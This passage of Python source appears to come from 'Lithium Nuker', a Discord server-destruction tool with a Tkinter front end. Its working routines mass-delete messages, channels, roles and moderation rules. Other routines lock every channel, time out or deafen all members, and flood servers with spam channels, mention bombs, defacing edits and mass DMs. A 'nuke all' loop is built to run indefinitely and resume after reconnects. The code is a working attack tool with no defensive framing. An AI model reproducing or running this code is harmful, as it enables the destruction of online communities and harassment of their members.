            try:
                pins = await ch.pins()
                for pin in pins:
                    if self._stopped():
                        break
                    await self.rate_handler.execute_with_backoff(pin.unpin(reason="Lithium Nuker"))
                    unpinned += 1
                if unpinned % 10 == 0:
                    self.log(f"[Mass Unpin] {unpinned} messages unpinned.", "info")
            except Exception as e:
                self.log(f"[Mass Unpin] Failed: {e}", "error")
            await asyncio.sleep(0.5)
        self.log(f"[Mass Unpin] Done. {unpinned} messages unpinned.", "success")
        self.state.running_commands.discard(cmd)

    async def permission_spam(self, guild):
        cmd = "permission_spam"
        self.state.running_commands.add(cmd)
        channels = list(guild.text_channels) + list(guild.voice_channels)
        corrupted = 0
        self.log(f"[Permission Spam] Locking down {len(channels)} channels.")
        deny_perms = discord.PermissionOverwrite(
            view_channel=False, send_messages=False, connect=False, speak=False
        )
        for ch in channels:
            if self._stopped():
                break
            try:
                for target in list(guild.roles) + [guild.default_role]:
                    if self._stopped():
                        break
                    try:
                        await self.rate_handler.execute_with_backoff(
                            ch.set_permissions(target, overwrite=deny_perms, reason="Lithium Nuker")
                        )
                    except Exception:
                        pass
                corrupted += 1
                if corrupted % 5 == 0:
                    self.log(f"[Permission Spam] {corrupted} channels locked.", "info")
            except Exception as e:
                self.log(f"[Permission Spam] Failed: {e}", "error")
            await asyncio.sleep(0.5)
        self.log(f"[Permission Spam] Done. {corrupted} channels corrupted.", "success")
        self.state.running_commands.discard(cmd)

    async def delete_events(self, guild):
        cmd = "delete_events"
        self.state.running_commands.add(cmd)
        try:
            events = await guild.fetch_scheduled_events()
        except Exception:
            events = []
        deleted = 0
        self.log(f"[Delete Events] Purging {len(events)} scheduled events.")
        for event in events:
            if self._stopped():
                break
            try:
                await self.rate_handler.execute_with_backoff(event.delete(reason="Lithium Nuker"))
                deleted += 1
            except Exception as e:
                self.log(f"[Delete Events] Failed: {e}", "error")
            await asyncio.sleep(0.3)
        self.log(f"[Delete Events] Done. {deleted} events deleted.", "success")
        self.state.running_commands.discard(cmd)

    async def delete_automod(self, guild):
        cmd = "delete_automod"
        self.state.running_commands.add(cmd)
        deleted = 0
        self.log("[Delete AutoMod] Attempting to purge AutoMod rules...")
        try:
            rules = await guild.fetch_automod_rules()
            for rule in rules:
                if self._stopped():
                    break
                try:
                    await self.rate_handler.execute_with_backoff(rule.delete(reason="Lithium Nuker"))
                    deleted += 1
                except Exception as e:
                    self.log(f"[Delete AutoMod] Failed: {e}", "error")
                await asyncio.sleep(0.3)
        except Exception as e:
            self.log(f"[Delete AutoMod] Fetch failed (likely no access): {e}", "warning")
        self.log(f"[Delete AutoMod] Done. {deleted} rules deleted.", "success")
        self.state.running_commands.discard(cmd)

    async def mass_purge(self, guild):
        cmd = "mass_purge"
        self.state.running_commands.add(cmd)
        channels = list(guild.text_channels)
        purged = 0
        self.log(f"[Mass Purge] Purging messages from {len(channels)} channels.")
        for ch in channels:
            if self._stopped():
                break
            try:
                async for msg in ch.history(limit=1000):
                    if self._stopped():
                        break
                    try:
                        await self.rate_handler.execute_with_backoff(msg.delete())
                        purged += 1
                    except Exception:
                        pass
                    if purged % 50 == 0:
                        self.log(f"[Mass Purge] {purged} messages deleted.", "info")
            except Exception as e:
                self.log(f"[Mass Purge] Failed #{ch.name}: {e}", "error")
            await asyncio.sleep(0.5)
        self.log(f"[Mass Purge] Done. {purged} messages purged.", "success")
        self.state.running_commands.discard(cmd)

    async def mass_role_assign(self, guild):
        cmd = "mass_role_assign"
        self.state.running_commands.add(cmd)
        members = [m for m in guild.members if not m.bot]
        roles = [r for r in guild.roles if r != guild.default_role and r < guild.me.top_role and not r.managed]
        assigned = 0
        self.log(f"[Mass Role Assign] Assigning random roles to {len(members)} members.")
        for m in members:
            if self._stopped():
                break
            if not await self._check_role_hierarchy(m):
                continue
            try:
                role = random.choice(roles) if roles else None
                if role:
                    await self.rate_handler.execute_with_backoff(
                        m.add_roles(role, reason="Lithium Nuker")
                    )
                    assigned += 1
                    if assigned % 10 == 0:
                        self.log(f"[Mass Role Assign] {assigned} roles assigned.", "info")
            except Exception as e:
                self.log(f"[Mass Role Assign] Failed {m}: {e}", "error")
            await asyncio.sleep(0.3)
        self.log(f"[Mass Role Assign] Done. {assigned} roles assigned.", "success")
        self.state.running_commands.discard(cmd)

    async def mass_role_remove(self, guild):
        cmd = "mass_role_remove"
        self.state.running_commands.add(cmd)
        members = [m for m in guild.members if not m.bot]
        removed = 0
        self.log(f"[Mass Role Remove] Stripping all roles from {len(members)} members.")
        for m in members:
            if self._stopped():
                break
            if not await self._check_role_hierarchy(m):
                continue
            try:
                roles_to_remove = [r for r in m.roles if r != guild.default_role and r < guild.me.top_role]
                if roles_to_remove:
                    await self.rate_handler.execute_with_backoff(
                        m.remove_roles(*roles_to_remove, reason="Lithium Nuker")
                    )
                    removed += 1
                    if removed % 10 == 0:
                        self.log(f"[Mass Role Remove] {removed} members stripped.", "info")
            except Exception as e:
                self.log(f"[Mass Role Remove] Failed {m}: {e}", "error")
            await asyncio.sleep(0.3)
        self.log(f"[Mass Role Remove] Done. {removed} members stripped.", "success")
        self.state.running_commands.discard(cmd)

    async def mass_voice_deafen(self, guild):
        cmd = "mass_voice_deafen"
        self.state.running_commands.add(cmd)
        members = [m for m in guild.members if not m.bot and m.voice]
        deafened = 0
        self.log(f"[Mass Voice Deafen] Targeting {len(members)} members in voice.")
        for m in members:
            if self._stopped():
                break
            try:
                await self.rate_handler.execute_with_backoff(
                    m.edit(deafen=True, mute=True, reason="Lithium Nuker")
                )
                deafened += 1
                if deafened % 5 == 0:
                    self.log(f"[Mass Voice Deafen] {deafened} members silenced.", "info")
            except Exception as e:
                self.log(f"[Mass Voice Deafen] Failed {m}: {e}", "error")
            await asyncio.sleep(0.3)
        self.log(f"[Mass Voice Deafen] Done. {deafened} members silenced.", "success")
        self.state.running_commands.discard(cmd)

    async def mass_timeout(self, guild):
        cmd = "mass_timeout"
        self.state.running_commands.add(cmd)
        members = [m for m in guild.members if not m.bot]
        timed_out = 0
        self.log(f"[Mass Timeout] Timing out {len(members)} members for 28 days.")
        for m in members:
            if self._stopped():
                break
            if not await self._check_role_hierarchy(m):
                continue
            try:
                await self.rate_handler.execute_with_backoff(
                    m.edit(timeout=datetime.now(timezone.utc) + timedelta(days=28), reason="Lithium Nuker")
                )
                timed_out += 1
                if timed_out % 10 == 0:
                    self.log(f"[Mass Timeout] {timed_out} members timed out.", "info")
            except Exception as e:
                self.log(f"[Mass Timeout] Failed {m}: {e}", "error")
            await asyncio.sleep(0.3)
        self.log(f"[Mass Timeout] Done. {timed_out} members timed out.", "success")
        self.state.running_commands.discard(cmd)

    async def spam_forums(self, guild):
        cmd = "spam_forums"
        self.state.running_commands.add(cmd)
        idx = 1
        self.log("[Spam Forums] Creating forum channels...")
        while not self._stopped():
            try:
                await self.rate_handler.execute_with_backoff(
                    guild.create_forum_channel(name=f"{BRAND_NAME}-forum-{idx}", reason="Lithium Nuker")
                )
                if idx % 5 == 0:
                    self.log(f"[Spam Forums] Created {idx} forums.", "info")
                idx += 1
            except discord.Forbidden:
                self.log("[Spam Forums] Forbidden, stopping.", "error")
                break
            except Exception as e:
                self.log(f"[Spam Forums] Error: {e}", "error")
                await asyncio.sleep(1.0)
            await asyncio.sleep(0.3)
        self.log(f"[Spam Forums] Done. {idx - 1} created.", "success")
        self.state.running_commands.discard(cmd)

    async def spam_stage(self, guild):
        cmd = "spam_stage"
        self.state.running_commands.add(cmd)
        idx = 1
        self.log("[Spam Stage] Creating stage channels...")
        while not self._stopped():
            try:
                await self.rate_handler.execute_with_backoff(
                    guild.create_stage_channel(name=f"{BRAND_NAME}-stage-{idx}", reason="Lithium Nuker")
                )
                if idx % 5 == 0:
                    self.log(f"[Spam Stage] Created {idx} stages.", "info")
                idx += 1
            except discord.Forbidden:
                self.log("[Spam Stage] Forbidden, stopping.", "error")
                break
            except Exception as e:
                self.log(f"[Spam Stage] Error: {e}", "error")
                await asyncio.sleep(1.0)
            await asyncio.sleep(0.3)
        self.log(f"[Spam Stage] Done. {idx - 1} created.", "success")
        self.state.running_commands.discard(cmd)

    async def mass_react_spam(self, guild):
        cmd = "mass_react_spam"
        self.state.running_commands.add(cmd)
        channels = list(guild.text_channels)
        reacted = 0
        emojis = ["💀", "🔥", "💩", "🖕", "😈", "🤡", "🗑️", "⚰️", "🪦", "☠️"]
        self.log(f"[Mass React Spam] Reacting to messages in {len(channels)} channels.")
        for ch in channels:
            if self._stopped():
                break
            try:
                async for msg in ch.history(limit=100):
                    if self._stopped():
                        break
                    try:
                        await self.rate_handler.execute_with_backoff(
                            msg.add_reaction(random.choice(emojis))
                        )
                        reacted += 1
                        if reacted % 50 == 0:
                            self.log(f"[Mass React Spam] {reacted} reactions added.", "info")
                    except Exception:
                        pass
                    await asyncio.sleep(0.1)
            except Exception as e:
                self.log(f"[Mass React Spam] Failed #{ch.name}: {e}", "error")
            await asyncio.sleep(0.5)
        self.log(f"[Mass React Spam] Done. {reacted} reactions added.", "success")
        self.state.running_commands.discard(cmd)

    async def mass_edit_spam(self, guild):
        cmd = "mass_edit_spam"
        self.state.running_commands.add(cmd)
        channels = list(guild.text_channels)
        edited = 0
        edit_messages = [
            "LITHIUM HACKS ON TOP",
            "GET NUKED BY DOUG JONES",
            "SERVER IS MINE NOW",
            "MP40 WAS HERE",
            "LITHIUM TOOLS OP"
        ]
        self.log(f"[Mass Edit Spam] Editing messages in {len(channels)} channels.")
        for ch in channels:
            if self._stopped():
                break
            try:
                async for msg in ch.history(limit=100):
                    if self._stopped():
                        break
                    if msg.author == guild.me:
                        try:
                            await self.rate_handler.execute_with_backoff(
                                msg.edit(content=random.choice(edit_messages))
                            )
                            edited += 1
                            if edited % 50 == 0:
                                self.log(f"[Mass Edit Spam] {edited} messages edited.", "info")
                        except Exception:
                            pass
                        await asyncio.sleep(0.1)
            except Exception as e:
                self.log(f"[Mass Edit Spam] Failed #{ch.name}: {e}", "error")
            await asyncio.sleep(0.5)
        self.log(f"[Mass Edit Spam] Done. {edited} messages edited.", "success")
        self.state.running_commands.discard(cmd)

    async def mass_mention_spam(self, guild):
        cmd = "mass_mention_spam"
        self.state.running_commands.add(cmd)
        channels = list(guild.text_channels)
        spammed = 0
        self.log(f"[Mass Mention Spam] Mention bombing {len(channels)} channels.")
        for ch in channels:
            if self._stopped():
                break
            try:
                members = [m.mention for m in guild.members if not m.bot][:50]
                mention_str = " ".join(members) if members else "@everyone"
                for _ in range(10):
                    if self._stopped():
                        break
                    try:
                        await self.rate_handler.execute_with_backoff(
                            ch.send(f"{mention_str} GET NUKED BY LITHIUM HACKS")
                        )
                        spammed += 1
                    except Exception:
                        pass
                    await asyncio.sleep(0.3)
                if spammed % 50 == 0:
                    self.log(f"[Mass Mention Spam] {spammed} mention bombs sent.", "info")
            except Exception as e:
                self.log(f"[Mass Mention Spam] Failed #{ch.name}: {e}", "error")
            await asyncio.sleep(0.5)
        self.log(f"[Mass Mention Spam] Done. {spammed} mention bombs sent.", "success")
        self.state.running_commands.discard(cmd)

    async def corrupt_widget(self, guild):
        cmd = "corrupt_widget"
        self.state.running_commands.add(cmd)
        self.log("[Corrupt Widget] Corrupting server widget settings...")
        try:
            await self.rate_handler.execute_with_backoff(
                guild.edit(widget_enabled=False, reason="Lithium Nuker")
            )
            self.log("[Corrupt Widget] Widget disabled.", "success")
        except Exception as e:
            self.log(f"[Corrupt Widget] Disable failed: {e}", "error")
        try:
            await self.rate_handler.execute_with_backoff(
                guild.edit(widget_channel=None, reason="Lithium Nuker")
            )
            self.log("[Corrupt Widget] Widget channel removed.", "success")
        except Exception as e:
            self.log(f"[Corrupt Widget] Channel removal failed: {e}", "error")
        try:
            await self.rate_handler.execute_with_backoff(
                guild.edit(default_notifications=discord.NotificationLevel.all_messages, reason="Lithium Nuker")
            )
            self.log("[Corrupt Widget] Notifications set to all messages.", "success")
        except Exception as e:
            self.log(f"[Corrupt Widget] Notification corrupt failed: {e}", "error")
        try:
            await self.rate_handler.execute_with_backoff(
                guild.edit(explicit_content_filter=discord.ExplicitContentFilterLevel.disabled, reason="Lithium Nuker")
            )
            self.log("[Corrupt Widget] Content filter disabled.", "success")
        except Exception as e:
            self.log(f"[Corrupt Widget] Filter disable failed: {e}", "error")
        self.log("[Corrupt Widget] Widget corruption complete.", "success")
        self.state.running_commands.discard(cmd)

    async def mass_dm_custom(self, guild, custom_message=""):
        cmd = "mass_dm_custom"
        self.state.running_commands.add(cmd)
        message = custom_message if custom_message else DEFAULT_DM_MESSAGE
        members = [m for m in guild.members if not m.bot]
        self.state.total_members = len(members)
        self.state.processed_count = 0
        success = failed = 0
        self.log(f"[Mass DM Custom] Starting. Target: {len(members)} members. Msg: {message[:50]}...")
        sem = asyncio.Semaphore(3)
        async def dm_one(member):
            nonlocal success, failed
            if self._stopped():
                return
            async with sem:
                try:
                    await self.rate_handler.execute_with_backoff(member.send(message))
                    success += 1
                except discord.Forbidden:
                    failed += 1
                except Exception as e:
                    failed += 1
                    self.log(f"[Mass DM Custom] Error {member}: {e}", "error")
                finally:
                    self.state.processed_count += 1
                    if self.state.processed_count % 10 == 0:
                        self.log(f"[Mass DM Custom] {self.state.processed_count}/{self.state.total_members}", "info")
                        if self.progress:
                            self.progress(cmd, self.state.processed_count, self.state.total_members)
                await asyncio.sleep(1.0 + random.uniform(0.2, 0.8))
        await asyncio.gather(*[dm_one(m) for m in members])
        self.log(f"[Mass DM Custom] Done. {success} sent, {failed} failed.", "success")
        self.state.running_commands.discard(cmd)

    async def nuke_all(self, guild):
        """Execute all nuke operations in sequence FOR ETERNITY.
        Once started, this CANNOT BE STOPPED. Runs 24/7 until the server is beyond dust."""
        cmd = "nuke_all"
        self.state.running_commands.add(cmd)
        self.state.nuke_all_active = True

        if getattr(self, 'bot', None):
            self.bot._nuke_all_guild_id = guild.id

        try:
            asyncio.create_task(self._spawn_persistent_webhook_spam())
        except Exception:
            pass

        self.log("☢️ [NUKE ALL] FULL SERVER ANNIHILATION INITIATED ☢️", "warning")
        self.log("☢️ [NUKE ALL] THIS CANNOT BE STOPPED. RUNNING 24/7. ☢️", "warning")
        self.log("☢️ [NUKE ALL] Webhook spam is now PERSISTENT — survives disconnect. ☢️", "warning")
        self.log("═" * 60, "warning")

        operations = [
            ("Deface Server", self.deface_server),
            ("Corrupt Widget", self.corrupt_widget),
            ("Delete All Channels", self.delete_channels),
            ("Delete All Roles", self.delete_roles),
            ("Delete All Emojis", self.delete_emojis),
            ("Delete All Stickers", self.delete_stickers),
            ("Delete Events", self.delete_events),
            ("Delete AutoMod", self.delete_automod),
            ("Mass Unpin", self.mass_unpin),
            ("Mass Purge", self.mass_purge),
            ("Mass Role Remove", self.mass_role_remove),
            ("Spam Channels", self.spam_channels),
            ("Spam Voice Channels", self.spam_voice_channels),
            ("Spam Forums", self.spam_forums),
            ("Spam Stage Channels", self.spam_stage),
            ("Spam Roles", self.spam_roles),
            ("Spam Webhooks", self.spam_webhooks),
            ("Spam Threads", self.spam_threads),
            ("Spam Embeds", self.spam_embeds),
            ("Mass Nickname", self.mass_nickname),
            ("Mass Pin Spam", self.mass_pin_spam),
            ("Permission Spam", self.permission_spam),
            ("Rename Channels", self.rename_channels),
            ("Invite Flood", self.invite_flood),
            ("Mass React Spam", self.mass_react_spam),
            ("Mass Edit Spam", self.mass_edit_spam),
            ("Mass Mention Spam", self.mass_mention_spam),
            ("Mass Kick", self.mass_kick),
            ("Mass Ban", self.mass_ban),
            ("Mass Timeout", self.mass_timeout),
            ("Mass Voice Deafen", self.mass_voice_deafen),
            ("Mass DM", lambda g: self.mass_dm(g, DEFAULT_DM_MESSAGE)),
        ]

        cycle_count = 0
        while True:
            cycle_count += 1
            self.state.total_operations = len(operations)
            self.state.completed_operations = 0
            self.log(f"☢️ [NUKE ALL] ===== CYCLE #{cycle_count} STARTING ===== ☢️", "warning")

            for op_name, op_coro in operations:
                self.log(f"[NUKE ALL] ▶ Phase: {op_name} (Cycle #{cycle_count})", "warning")
                try:
                    await op_coro(guild)
                    self.state.completed_operations += 1
                    if self.progress:
                        self.progress("nuke_all", self.state.completed_operations, self.state.total_operations)
                except Exception as e:
                    self.log(f"[NUKE ALL] '{op_name}' failed: {e}", "error")
                await asyncio.sleep(0.5)

            self.log(f"☢️ [NUKE ALL] ===== CYCLE #{cycle_count} COMPLETE ===== ☢️", "warning")
            self.log("☢️ [NUKE ALL] Server rebuild detected. Re-annihilating... ☢️", "warning")
            self.log("═" * 60, "warning")
            await asyncio.sleep(2.0)

class LithiumNuker(tk.Tk):
    def __init__(self):
        super().__init__()
        self.title(APP_TITLE)
        self.geometry(f"{APP_WIDTH}x{APP_HEIGHT}")
        self.minsize(APP_MIN_WIDTH, APP_MIN_HEIGHT)
        self.configure(bg=BG_DARK)
        self.state = OperationState()
        self.bridge = AsyncBridge()
        self.bridge.start()
        self.executor = None
        self.bot = None
        self.selected_guild = None
        self.glitch_effect = None
        self._token = None  
        self._build_ui()
        self.protocol("WM_DELETE_WINDOW", self._on_close)

    def _build_ui(self):
        try:
            self.glitch_effect = HackerGlitch(self)
        except Exception:
            pass
        banner_frame = tk.Frame(self, bg=BG_DARK)
        banner_frame.pack(pady=(5, 2), fill="x")
        self.banner_text = tk.Text(
            banner_frame, height=9, width=110,
            font=("Courier New", 7, "bold"),
            fg=PURPLE_BRIGHT, bg=BG_DARK,
            borderwidth=0, highlightthickness=0,
            state=tk.DISABLED, wrap=tk.NONE
        )
        self.banner_text.pack()
        self.banner_text.config(state=tk.NORMAL)
        self.banner_text.insert("1.0", BANNER)
        self.banner_text.tag_configure("glow", foreground=PURPLE_BRIGHT)
        self.banner_text.tag_add("glow", "1.0", "end")
        self.banner_text.config(state=tk.DISABLED)
        auth_frame = tk.Frame(self, bg=BG_DARK)
        auth_frame.pack(pady=(2, 2), fill="x")
        auth_left = tk.Frame(auth_frame, bg=BG_DARK)
        auth_left.pack(side="left", padx=20, fill="x", expand=True)
        tk.Label(auth_left, text="Discord Bot Token:", fg=TEXT_GRAY, bg=BG_DARK,
                 font=("Segoe UI", 9)).pack(anchor="w")
        self.token_entry = tk.Entry(
            auth_left, show="*", width=50, font=("Consolas", 9),
            bg="#1a1a1a", fg=TEXT_WHITE, insertbackground=TEXT_WHITE,
            borderwidth=1, relief="flat"
        )
        self.token_entry.pack(fill="x", pady=(2, 0))
        auth_right = tk.Frame(auth_frame, bg=BG_DARK)
        auth_right.pack(side="right", padx=20)
        self.connect_btn = tk.Button(
            auth_right, text="💀 CONNECT", font=("Segoe UI", 10, "bold"),
            bg=PURPLE, fg=TEXT_WHITE,
            activebackground=HOVER_PURPLE, activeforeground=TEXT_WHITE,
            borderwidth=0, padx=20, pady=4, cursor="hand2",
            relief="flat", command=self._on_connect
        )
        self.connect_btn.pack(pady=(5, 0))
        self._bind_hover(self.connect_btn, PURPLE, HOVER_PURPLE, PRESS_PURPLE)
        self.status_label = tk.Label(
            auth_right, text="⚪ Awaiting Auth...",
            fg=TEXT_GRAY, bg=BG_DARK, font=("Segoe UI", 9)
        )
        self.status_label.pack(pady=(2, 0))
        self.guild_frame = tk.Frame(self, bg=BG_DARK)
        self.guild_frame.pack(pady=(2, 2), fill="x", padx=20)
        guild_left = tk.Frame(self.guild_frame, bg=BG_DARK)
        guild_left.pack(side="left", fill="x", expand=True)
        tk.Label(guild_left, text="Target Guild:", fg=TEXT_GRAY, bg=BG_DARK,
                 font=("Segoe UI", 9)).pack(anchor="w")
        self.guild_var = tk.StringVar()
        self.guild_dropdown = ttk.Combobox(
            guild_left, textvariable=self.guild_var,
            state="readonly", font=("Segoe UI", 9), width=50
        )
        self.guild_dropdown.pack(fill="x", pady=(2, 0))
        self.guild_dropdown.bind("<<ComboboxSelected>>", self._on_guild_selected)
        prog_frame = tk.Frame(self.guild_frame, bg=BG_DARK)
        prog_frame.pack(side="right", padx=(10, 0))
        self.progress_var = tk.DoubleVar(value=0.0)
        self.progress_bar = ttk.Progressbar(
            prog_frame, variable=self.progress_var,
            maximum=100, length=200
        )
        self.progress_bar.pack()
        self.progress_label = tk.Label(
            prog_frame, text="", fg=TEXT_CYAN, bg=BG_DARK,
            font=("Segoe UI", 7)
        )
        self.progress_label.pack()
        cmd_container = tk.Frame(self, bg=BG_DARK)
        cmd_container.pack(pady=(5, 5), fill="both", expand=False, padx=10)
        tk.Label(cmd_container, text="⚡ NUKE VECTORS — Select Operation:",
                 fg=PURPLE_BRIGHT, bg=BG_DARK,
                 font=("Segoe UI", 10, "bold")).pack(anchor="w", padx=5, pady=(0, 2))
        canvas_frame = tk.Frame(cmd_container, bg=BG_DARK, bd=1, relief="solid", highlightbackground="#333333")
        canvas_frame.pack(fill="both", expand=True)
        self.cmd_canvas = tk.Canvas(canvas_frame, bg=BG_DARK, highlightthickness=0, height=280)
        scrollbar = tk.Scrollbar(canvas_frame, orient="vertical", command=self.cmd_canvas.yview)
        self.cmd_canvas.configure(yscrollcommand=scrollbar.set)
        scrollbar.pack(side="right", fill="y")
        self.cmd_canvas.pack(side="left", fill="both", expand=True)
        self.cmd_scroll_frame = tk.Frame(self.cmd_canvas, bg=BG_DARK)
        self.cmd_canvas_window = self.cmd_canvas.create_window((0, 0), window=self.cmd_scroll_frame, anchor="nw")
        self.cmd_buttons: Dict[str, tk.Button] = {}
        def make_btn(parent, text, cmd, width=16, height=1):
            btn = tk.Button(
                parent, text=text, font=("Segoe UI", 8, "bold"),
                bg=BUTTON_DISABLED_BG, fg=TEXT_GRAY,
                activebackground=HOVER_PURPLE, activeforeground=TEXT_WHITE,
                borderwidth=0, width=width, height=height, cursor="hand2",
                relief="flat", state=tk.DISABLED, command=cmd
            )
            return btn
        specs = [
            ("mass_dm", "1. Mass DM", self._on_mass_dm),
            ("mass_kick", "2. Mass Kick", self._on_mass_kick),
            ("mass_ban", "3. Mass Ban", self._on_mass_ban),
            ("mass_purge", "4. Mass Purge", self._on_mass_purge),
            ("spam_channels", "5. Spam Chans", self._on_spam_channels),
            ("spam_voice", "6. Spam VC", self._on_spam_voice),
            ("spam_threads", "7. Spam Threads", self._on_spam_threads),
            ("spam_roles", "8. Spam Roles", self._on_spam_roles),
            ("delete_channels", "9. Del Chans", self._on_delete_channels),
            ("delete_roles", "10. Del Roles", self._on_delete_roles),
            ("delete_emojis", "11. Del Emojis", self._on_delete_emojis),
            ("delete_stickers", "12. Del Stickers", self._on_delete_stickers),
            ("spam_embeds", "13. Spam Embeds", self._on_spam_embeds),
            ("spam_webhooks", "14. Webhook Bomb", self._on_spam_webhooks),
            ("mass_nickname", "15. Mass Nick", self._on_mass_nickname),
            ("rename_channels", "16. Rename Chans", self._on_rename_channels),
            ("deface_server", "17. Deface Svr", self._on_deface_server),
            ("invite_flood", "18. Invite Flood", self._on_invite_flood),
            ("mass_pin_spam", "19. Pin Spam", self._on_mass_pin_spam),
            ("mass_unpin", "20. Mass Unpin", self._on_mass_unpin),
            ("permission_spam", "21. Perm Spam", self._on_permission_spam),
            ("delete_events", "22. Del Events", self._on_delete_events),
            ("delete_automod", "23. Del AutoMod", self._on_delete_automod),
            ("mass_role_assign", "24. Role Assign", self._on_mass_role_assign),
            ("mass_role_remove", "25. Role Strip", self._on_mass_role_remove),
            ("mass_voice_deafen", "26. Voice Deafen", self._on_mass_voice_deafen),
            ("mass_timeout", "27. Mass Timeout", self._on_mass_timeout),
            ("spam_forums", "28. Spam Forums", self._on_spam_forums),
            ("spam_stage", "29. Spam Stage", self._on_spam_stage),
            ("mass_react_spam", "30. React Spam", self._on_mass_react_spam),
            ("mass_edit_spam", "31. Edit Spam", self._on_mass_edit_spam),
            ("mass_mention_spam", "32. Mention Spam", self._on_mass_mention_spam),
            ("corrupt_widget", "33. Corrupt Widget", self._on_corrupt_widget),
            ("mass_dm_custom", "34. Custom DM", self._on_mass_dm_custom),
        ]
        cols = 6
        for i, (cid, label, cmd) in enumerate(specs):
            row = i // cols
            col = i % cols
            btn = make_btn(self.cmd_scroll_frame, label, cmd)
            btn.grid(row=row, column=col, padx=2, pady=2, sticky="nsew")
            self.cmd_buttons[cid] = btn
        for c in range(cols):
            self.cmd_scroll_frame.grid_columnconfigure(c, weight=1)
        self.cmd_scroll_frame.bind("<Configure>", self._on_frame_configure)
        self.cmd_canvas.bind("<Configure>", self._on_canvas_configure)
        action_frame = tk.Frame(self, bg=BG_DARK)
        action_frame.pack(pady=(2, 5), fill="x", padx=20)
        self.nuke_all_btn = tk.Button(
            action_frame, text="☢️ NUKE ALL — FULL ANNIHILATION ☢️",
            font=("Segoe UI", 12, "bold"),
            bg="#8B0000", fg=TEXT_WHITE,
            activebackground="#ff0000", activeforeground=TEXT_WHITE,
            borderwidth=2, relief="raised",
            padx=15, pady=6, cursor="hand2",
            state=tk.DISABLED, command=self._on_nuke_all
        )
        self.nuke_all_btn.pack(side="left", fill="x", expand=True, padx=(0, 5))
        self._bind_hover(self.nuke_all_btn, "#8B0000", "#cc0000", "#660000")
        self.cmd_buttons["nuke_all"] = self.nuke_all_btn
        self.stop_btn = tk.Button(
            action_frame, text="🛑 STOP",
            font=("Segoe UI", 12, "bold"),
            bg="#cc0000", fg=TEXT_WHITE,
            activebackground="#ff0000", activeforeground=TEXT_WHITE,
            borderwidth=0, padx=20, pady=6, cursor="hand2",
            relief="flat", command=self._on_emergency_stop, state=tk.DISABLED
        )
        self.stop_btn.pack(side="right")
        log_frame = tk.Frame(self, bg=BG_DARK)
        log_frame.pack(fill="both", expand=True, padx=20, pady=(2, 10))
        log_header = tk.Frame(log_frame, bg=BG_DARK)
        log_header.pack(fill="x")
        tk.Label(log_header, text="📟 Live Operation Log:", fg=TEXT_GRAY, bg=BG_DARK,
                 font=("Segoe UI", 9, "bold")).pack(side="left")
        self.log_text = tk.Text(
            log_frame, font=("Consolas", 8), bg=BG_LOG, fg=TEXT_GREEN,
            insertbackground=TEXT_GREEN, borderwidth=1, relief="flat",
            wrap=tk.WORD, height=10
        )
        scrollbar = tk.Scrollbar(log_frame, command=self.log_text.yview, bg=BG_DARK)
        self.log_text.configure(yscrollcommand=scrollbar.set)
        self.log_text.pack(side="left", fill="both", expand=True)
        scrollbar.pack(side="right", fill="y")
        for tag, color in [("info", TEXT_WHITE), ("success", TEXT_GREEN),
                           ("error", TEXT_RED), ("warning", TEXT_YELLOW),
                           ("nuke", TEXT_ORANGE)]:
            self.log_text.tag_configure(tag, foreground=color)

    def _on_frame_configure(self, event=None):
        self.cmd_canvas.configure(scrollregion=self.cmd_canvas.bbox("all"))
    def _on_canvas_configure(self, event):
        self.cmd_canvas.itemconfig(self.cmd_canvas_window, width=event.width)
    def _bind_hover(self, w, default, hover, press):
        w.bind("<Enter>", lambda e: w.configure(bg=hover))
        w.bind("<Leave>", lambda e: w.configure(bg=default))
        w.bind("<ButtonPress-1>", lambda e: w.configure(bg=press))
        w.bind("<ButtonRelease-1>", lambda e: w.configure(bg=hover))

    def log(self, msg, level="info"):
        ts = datetime.now().strftime("[%H:%M:%S]")
        def _write():
            self.log_text.insert(tk.END, f"{ts} {msg}\n", level)
            lines = int(self.log_text.index('end-1c').split('.')[0])
            if lines > 1000:
                self.log_text.delete('1.0', f'{lines - 950}.0')
            self.log_text.see(tk.END)
        self.after(0, _write)

    def update_progress(self, cmd_name, current, total):
        def _update():
            pct = (current / total * 100) if total > 0 else 0
            self.progress_var.set(pct)
            self.progress_label.config(text=f"{cmd_name}: {current}/{total} ({pct:.0f}%)")
        self.after(0, _update)
    def _on_connect(self):
        token = self.token_entry.get().strip()
        if not token:
            messagebox.showwarning("Missing Token", "Enter a bot token.")
            return
        self._token = token
        self.connect_btn.config(state=tk.DISABLED, text="⏳ Connecting...")
        self.status_label.config(text="🟡 Connecting...", fg=TEXT_YELLOW)

        def on_ready(bot):
            self.after(0, self._handle_ready, bot)
        def on_disconnect():
            self.after(0, self._handle_disconnect)

        self.bot = NukerBot(on_ready, on_disconnect, token=token)
        self.executor = CommandExecutor(self.log, self.state, self.update_progress)
        self.executor.bot = self.bot
        self.state.stop_event = asyncio.Event()

        async def start():
            try:
                await self.bot.start(token, reconnect=True)
            except discord.LoginFailure:
                self.after(0, self._handle_auth_fail, "Invalid token.")
            except Exception as e:
                self.after(0, self._handle_auth_fail, str(e))
        self.bridge.schedule(start())

    def _handle_ready(self, bot):
        self.state.is_authenticated = True
        self.connect_btn.config(state=tk.NORMAL, text="💀 CONNECT")
        try:
            discrim = getattr(bot.user, 'discriminator', '0')
        except Exception:
            discrim = '0'
        self.status_label.config(
            text=f"🟢 AUTHENTICATED — {bot.user.name}#{discrim}",
            fg=TEXT_GREEN
        )
        guilds = list(bot.guilds)
        if not guilds:
            self.log("Bot is not in any guild.", "error")
            return
        self.guild_dropdown['values'] = [f"{g.name} | {g.member_count} members | ID: {g.id}" for g in guilds]
        if len(guilds) == 1:
            self.guild_dropdown.current(0)
            self._set_target_guild(guilds[0])
        if self.bot and self.bot._nuke_all_guild_id and self.executor and self.executor.state.nuke_all_active:
            for g in guilds:
                if g.id == self.bot._nuke_all_guild_id:
                    self.log(f"☢️ [AUTO-RESUME] Reconnected to target guild. Resuming NUKE ALL on '{g.name}' ☢️", "nuke")
                    self._set_target_guild(g)
                    self._run_cmd(self.executor.nuke_all, "nuke_all")
                    break

    def _handle_disconnect(self):
        self.state.is_authenticated = False
        self.status_label.config(text="🔴 DISCONNECTED — Auto-reconnect active...", fg=TEXT_RED)
        self.log("🔴 Bot disconnected. Auto-reconnect engaged for NUKE ALL continuity.", "warning")
        if not (self.executor and self.executor.state.nuke_all_active):
            self._disable_commands()

    def _handle_auth_fail(self, msg):
        self.connect_btn.config(state=tk.NORMAL, text="💀 CONNECT")
        self.status_label.config(text=f"🔴 FAILED — {msg}", fg=TEXT_RED)
